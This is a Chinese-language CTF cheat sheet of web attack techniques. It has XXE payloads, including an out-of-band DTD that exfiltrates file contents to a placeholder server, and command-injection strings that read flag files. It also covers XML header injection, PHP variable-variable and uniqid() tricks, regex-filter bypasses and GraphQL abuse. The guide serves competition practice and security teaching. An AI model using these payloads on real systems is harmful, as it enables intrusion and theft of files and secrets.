# CTF Web - XXE、XML 注入、命令注入、GraphQL

XXE payload、XML 注入、PHP 可变变量技巧、顺序正则绕过、命令注入以及 GraphQL 利用。关于核心服务端注入（PHP 类型混淆、文件包含、SSTI、SSRF），参见 [server-side.md](server-side.md)。

## 目录
- [XXE（XML External Entity）](#xxe-xml-external-entity)
  - [基础 XXE](#basic-xxe)
  - [带外部 DTD 的 OOB XXE](#oob-xxe-with-external-dtd)
  - [通过 DOCX/Office XML 上传实现 XXE（School CTF 2016）](#xxe-via-docxoffice-xml-upload-school-ctf-2016)
  - [通过 svglib 到 PNG 管线实现 SVG XXE（P.W.N. CTF 2018）](#svg-xxe-via-svglib-to-png-pipeline-pwn-ctf-2018)
- [通过 X-Forwarded-For 请求头进行 XML 注入（Pwn2Win 2016）](#xml-injection-via-x-forwarded-for-header-pwn2win-2016)
- [PHP 可变变量（$$var）滥用（bugs_bunny 2017）](#php-variable-variables-var-abuse-bugs_bunny-2017)
- [PHP uniqid() 可预测文件名（EKOPARTY 2017）](#php-uniqid-predictable-filename-ekoparty-2017)
- [顺序正则替换绕过（Tokyo Westerns 2017）](#sequential-regex-replacement-bypass-tokyo-westerns-2017)
- [命令注入](#command-injection)
  - [换行符绕过](#newline-bypass)
  - [不完整黑名单绕过](#incomplete-blocklist-bypass)
  - [通过 CGI 的 Sendmail 参数注入（SECCON 2015）](#sendmail-parameter-injection-via-cgi-seccon-2015)
  - [多条形码拼接为 Shell 注入（BSidesSF 2024）](#multi-barcode-concatenation-to-shell-injection-bsidessf-2024)
  - [通过 URL 路径的 Git CLI 换行注入（BSidesSF 2026）](#git-cli-newline-injection-via-url-path-bsidessf-2026)
- [GraphQL 注入与利用（Hack.lu CTF 2020、HeroCTF v5）](#graphql-injection-and-exploitation-hacklu-ctf-2020-heroctf-v5)
  - [Introspection 与模式发现](#introspection-and-schema-discovery)
  - [利用查询批处理与别名绕过速率限制](#query-batching-and-aliasing-for-rate-limit-bypass)
  - [字符串插值注入](#string-interpolation-injection)

---

## XXE（XML External Entity）

### 基础 XXE
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>
```

### 带外部 DTD 的 OOB XXE
托管 evil.dtd：
```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/flag.txt">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'https://YOUR-SERVER/flag?b64=%file;'>">
%eval; %exfil;
```

### 通过 DOCX/Office XML 上传实现 XXE（School CTF 2016）

DOCX 文件是包含 XML 的 ZIP 归档。修改 DOCX 内部的 `[Content_Types].xml` 以注入 XXE payload，这些 payload 会在服务器解析上传文档时执行。

```bash
# Step 1: Create a minimal DOCX and extract it
mkdir docx_exploit && cd docx_exploit
unzip template.docx

# Step 2: Inject XXE into [Content_Types].xml
cat > '[Content_Types].xml' << 'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/index.php">
]>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
  <Override PartName="/hack" ContentType="&xxe;"/>
</Types>
EOF

# Step 3: Repackage as DOCX
zip -r exploit.docx '[Content_Types].xml' word/ _rels/

# Step 4: Upload to target
curl -F "file=@exploit.docx" http://target/upload
# Response or error message may contain base64-encoded file contents
```

**关键洞察：** 任何基于 ZIP+XML 的文件格式（DOCX、XLSX、PPTX、ODT、SVG+ZIP）都可以携带 XXE payload。解析器通常首先处理 `[Content_Types].xml`，使其成为理想的注入点。使用 `php://filter/convert.base64-encode` 进行二进制安全的回传。

### 通过 svglib 到 PNG 管线实现 SVG XXE（P.W.N. CTF 2018）

**模式：** 服务使用 `svglib` + `reportlab` 将用户上传的 SVG 转换为 PNG。SVG 解析器在光栅化之前会展开外部实体，因此引用在 `<text>` 元素内的 XXE 实体最终会被*绘制*到 PNG 上。

```xml
<?xml version="1.0" standalone="no"?>
<!DOCTYPE foo [<!ENTITY dat SYSTEM "file:///opt/key.txt">]>
<svg xmlns="http://www.w3.org/2000/svg" width="200mm" height="10mm">
  <text x="10" y="15" font-size="4" fill="red">&dat;</text>
</svg>
```

生成的 PNG 中包含以可见文本形式渲染的 flag。下载该 PNG 并用 OCR 或肉眼查看。

**关键洞察：** 任何 SVG 到图像的转换链（`svglib`、`cairosvg`、`rsvg-convert`、librsvg）都会在解析时解析 XXE 实体，因此文件内容可以通过图像通道走私出来。内容出现在像素中而非元数据中——grep 无用，直接打开图像查看。

**参考：** P.W.N. CTF 2018 — SVG2PNG，writeup 12064

---

## 通过 X-Forwarded-For 请求头进行 XML 注入（Pwn2Win 2016）

应用程序未经净化地根据 HTTP 请求头（例如 `X-Forwarded-For`）构造 XML。XML 解析的“首个标签优先”语义允许注入任意元素：

```http
X-Forwarded-For: 1.2.3.4</ip><admin>true</admin><ip>4.3.2.1
```

产生：`<session><ip>1.2.3.4</ip><admin>true</admin><ip>4.3.2.1</ip><admin>false</admin></session>` —— XML 解析器取第一个 `<admin>true</admin>`，忽略后面合法的 `<admin>false</admin>`。

**关键洞察：** 当服务器未经转义就根据请求头的值构造 XML 时，可通过 HTTP 请求头进行 XML 注入。首次匹配语义可被重复标签利用。检查任何以结构化数据形式出现在服务器响应或日志中的请求头（`X-Forwarded-For`、`User-Agent`、`Referer`）。

---

## PHP 可变变量（$$var）滥用（bugs_bunny 2017）

**模式：** PHP 的可变变量（`$$key`）允许把一个变量的值用作另一个变量的名称。当循环遍历 GET/POST 参数并将其赋值为 `$$key = $$value` 时，提供 `?_200=flag` 会在 `$flag` 被覆盖之前将其值捕获到 `$_200` 中。

```php
// Vulnerable pattern: loop that processes GET parameters as variable aliases
foreach ($_GET as $key => $value) {
    $$key = $$value;  // e.g., key="_200", value="flag" → $_200 = $flag
}
// Later: echo $_200;  // outputs the flag
```

```bash
# Supply a "safe" output variable name as key, protected variable name as value
curl "http://target/page.php?_200=flag"
# PHP executes: $_200 = $flag → flag is now in $_200 which gets echoed
```

**如何找到输出变量：** 在源码中查找以 HTTP 状态码开头的变量（例如 `$_200`、`$_404`），或任何名称以下划线开头且被 echo 到输出的变量。

**关键洞察：** `$$key` 会创建任意变量别名；用 `$$key = $$value` 遍历 GET/POST 参数时，攻击者可以把受保护的变量（如 `$flag`）重定向到任何由自己控制的输出变量中——只需把输出变量名作为 key、把机密变量名作为 value 即可。

---

## PHP uniqid() 可预测文件名（EKOPARTY 2017）

**模式：** PHP 的 `uniqid()` 内部使用 `gettimeofday()`。前 8 个十六进制字符编码了以秒为单位的 Unix 时间戳，使得文件名在一个有限的时间窗口内可被预测。

```php
// Vulnerable: uses uniqid() to name an uploaded/generated file
$filename = uniqid() . '_flag.txt';
// e.g., "5a1b2c3d4e5f6_flag.txt" where first 8 chars = hex(unix_timestamp)
```

```python
import requests
import time

# Know approximate upload time (from server Date header, challenge hint, etc.)
start_ts = int(time.time()) - 60   # 60 second window before now
end_ts   = int(time.time()) + 10

for ts in range(start_ts, end_ts):
    hex_prefix = format(ts, '08x')
    url = f'http://target/uploads/{hex_prefix}_flag.txt'
    r = requests.get(url)
    if r.status_code == 200:
        print(f"Found: {url}")
        print(r.text)
        break
```

**缩小时间窗口：** 服务器的 `Date` 响应头会告诉你服务器当前时间。在触发文件创建时记录它；文件名中的时间戳将与那一秒匹配。

**关键洞察：** PHP `uniqid()` 的前 8 个十六进制字符 = 以秒为单位的 Unix 时间戳。在已知时间窗口内文件完全可预测——暴力破解的复杂度为 O(窗口内的秒数)，通常不超过 100 次请求。

---

## 顺序正则替换绕过（Tokyo Westerns 2017）

**模式：** 当净化器按顺序（而非同时）执行正则替换时，第一次替换可能产生一个本应被第二次替换捕获的子串——但由于第二次替换已经运行过（或第一次在第二次之后运行），危险模式得以幸存。

```php
// Vulnerable: replacements run in sequence on the same string
$input = preg_replace('/on\w+=\S+/', '', $input);   // pass 1: strip event handlers
$input = preg_replace('/<script[^>]*>/', '', $input); // pass 2: strip script tags
```

```text
# Embed the dangerous tag inside the blocked pattern so removal reconstructs it:
# Input: <scr<script>ipt>
# Pass 2 strips inner <script> → leaves: <script>
# The outer "scr...ipt" scaffolding is reassembled after the inner match is removed.
```

```bash
# Practical bypass — embed the dangerous string inside the blocked string:
# If filter strips "script" then strips "on.*=":
curl "http://target/" --data 'input=<img sron=c onerror=alert(1)>'
# Pass 1 strips "onerror=" leaving  <img src onerror=alert(1)> with partial strip
# Exact bypass depends on regex — test with variations like:
# <scr\x00ipt>, <scr ipt>, embed keyword inside itself
```

**关键洞察：** 顺序正则替换会让第 N 轮重建出第 M 轮已检查过的内容。第一次替换产生了一个第二次替换本应捕获的模式，但由于第二次已经运行过（或第一次最后运行），重建出的危险模式得以通过。始终应以单次幂等方式应用净化，或使用基于解析器的净化器。

---

## 命令注入

### 换行符绕过
```bash
curl -X POST http://target/ --data-urlencode "target=127.0.0.1
cat flag.txt"
curl -X POST http://target/ -d "ip=127.0.0.1%0acat%20flag.txt"
```

### 不完整黑名单绕过
当 cat/head/less 被禁用时：`sed -n p flag.txt`、`awk '{print}'`、`tac flag.txt`
常被遗漏的：`;` 分号、反引号、`$()` 替换

### 通过 CGI 的 Sendmail 参数注入（SECCON 2015）

当 CGI 脚本将用户输入通过 `sendmail`（借助 `open()` 管道）传递时：

```perl
open(SH, "|/usr/sbin/sendmail -bm '$user_input'");
```

通过跳出引号上下文注入 shell 命令：

```bash
mail=' -bp|ls SECRETS #
mail=' -bp|cat SECRETS/backdoor123.php #
```

`-bp` 标志强制 sendmail 进入队列打印模式（非交互式），而 `|` 则管道到 shell。发现链：找到 `.cgi_bak` 备份文件以读取源码 → 定位注入点 → 执行命令。

### 多条形码拼接为 Shell 注入（BSidesSF 2024）

当服务处理包含条形码的图像（通过 zbar/zxing）时，同一图像中的多个条形码会被拼接成单个字符串。利用方式是将一个合法条形码与一个恶意的 Code128 条形码组合：

1. **创建合法条形码：** 生成能通过类型校验的 UPC/EAN-13 条形码
2. **创建注入条形码：** 生成包含 shell 元字符的 Code128 条形码：
   ```text
   test", "node": "hi'; cat /flag > /tmp/out; #
   ```
3. **合并为单张图像：** `montage valid.png malicious.png -tile 2x1 combined.png`
4. **上传：** 扫描器读取两个条形码，拼接它们的值，然后传给 system() 调用或 JSON 解析器

```bash
# Generate Code128 barcode with injection payload
python3 -c "
import barcode
from barcode.writer import ImageWriter
code = barcode.get('code128', 'test\", \"node\": \"x\x27; cat /flag >&5; #', writer=ImageWriter())
code.save('inject')
"
# Combine with valid UPC barcode
montage valid_upc.png inject.png -tile 2x1 -geometry +0+0 payload.png
```

**关键洞察：** 条形码库会处理图像中检测到的所有条形码。类型校验（例如“必须是 UPC”）可能只检查第一个条形码，而来自所有条形码的拼接输出会流入下游处理。这类似于 HTTP 参数污染，只不过针对的是视觉数据。

### 通过 URL 路径的 Git CLI 换行注入（BSidesSF 2026）

**模式（gitfab）：** 一个基于 Web 的仓库查看器使用反引号调用 git CLI：`` `git show "#{path}"` ``。应用程序净化了 shell 元字符（`<`、`>`、`|`、`;`、`&`），但允许换行符。path 参数中经过 URL 编码的换行符（`%0a`）可跳出 git 命令并注入任意 shell 命令。

```text
GET /file/test%22%0acat%20/home/ctf/flag.txt%0aecho%20%22 HTTP/1.1
```

解码后变为：
```bash
git show "test"
cat /home/ctf/flag.txt
echo ""
```

```ruby
require 'httparty'

# URL-encode newline injection
path = 'test"%0acat /home/ctf/flag.txt%0aecho "'
response = HTTParty.get("http://target/file/#{URI.encode_www_form_component(path)}")
puts response.body
```

**关键洞察：** 换行符（`\n`、`%0a`）在命令注入过滤器中经常被忽视。虽然 `;`、`|` 和 `&` 通常会被拦截，但换行符在 shell 中充当命令分隔符，并且在 URL 中是合法的。任何通过字符串插值（反引号、`system()`、`popen()`）将 URL 路径组件传给 shell 命令的应用程序，若未过滤换行符，都存在漏洞。

**何时识别：** Web 应用与 git、svn 或其他 CLI 工具交互。源码显示存在带部分净化的 shell 插值。在 URL 参数中用 `%0a`（换行）和 `%0d%0a`（CRLF）进行测试。

**防御检查：** 过滤器是否拦截 `\n`（0x0a）？它使用的是白名单而非黑名单吗？它使用的是 `execve()`（无 shell）而非 `system()`（有 shell）吗？

---

## GraphQL 注入与利用（Hack.lu CTF 2020、HeroCTF v5）

### Introspection 与模式发现

```graphql
# Full schema enumeration (often left enabled in CTFs)
{__schema{types{name,fields{name,args{name,type{name}}}}}}

# Shortened introspection query
{__type(name:"Query"){fields{name,type{name,ofType{name}}}}}

# Find all mutations
{__schema{mutationType{fields{name,args{name,type{name}}}}}}

# Find hidden types
{__schema{types{name,kind,description}}}
```

### 利用查询批处理与别名绕过速率限制

```graphql
# Execute same mutation N times in single request via aliases
mutation {
  a1: increaseVote(id: "target") { count }
  a2: increaseVote(id: "target") { count }
  a3: increaseVote(id: "target") { count }
  # ... repeat 1337 times
}

# Or via array batching (if supported):
# POST body: [{"query":"mutation{vote(id:\"x\"){ok}}"}, {"query":"mutation{vote(id:\"x\"){ok}}"}, ...]
```

### 字符串插值注入

```javascript
// Vulnerable server code pattern:
const query = `mutation { doAction(input: "${userInput}") { result } }`;

// Injection payload:
// userInput = ") { result } } mutation { adminAction(secret: true) { flag } } #"
// Resulting query:
// mutation { doAction(input: "") { result } } mutation { adminAction(secret: true) { flag } } #") { result } }
```

**关键洞察：** GraphQL 将查询语言的强大能力与类 REST 端点结合在一起。三大主要攻击面：(1) introspection 会泄露完整的 API 模式；(2) 查询批处理/别名可以绕过速率限制并放大操作次数；(3) 服务端查询构造中的字符串插值会带来类似于 SQLi 的注入。

---

*另见：[server-side-exec.md](server-side-exec.md) 了解代码执行攻击（Ruby/Perl/JS/LaTeX/Prolog 注入、PHP preg_replace /e、ReDoS、文件上传至 RCE、PHP 反序列化、XPath 注入、Thymeleaf SpEL SSTI），以及 [server-side-exec-2.md](server-side-exec-2.md) 了解 SQLi 关键字碎片化、SQL WHERE 绕过、通过 DNS 的 SQL、bash 花括号展开、Common Lisp 注入、PHP7 OPcache、PNG/PHP 多语言文件上传等。*
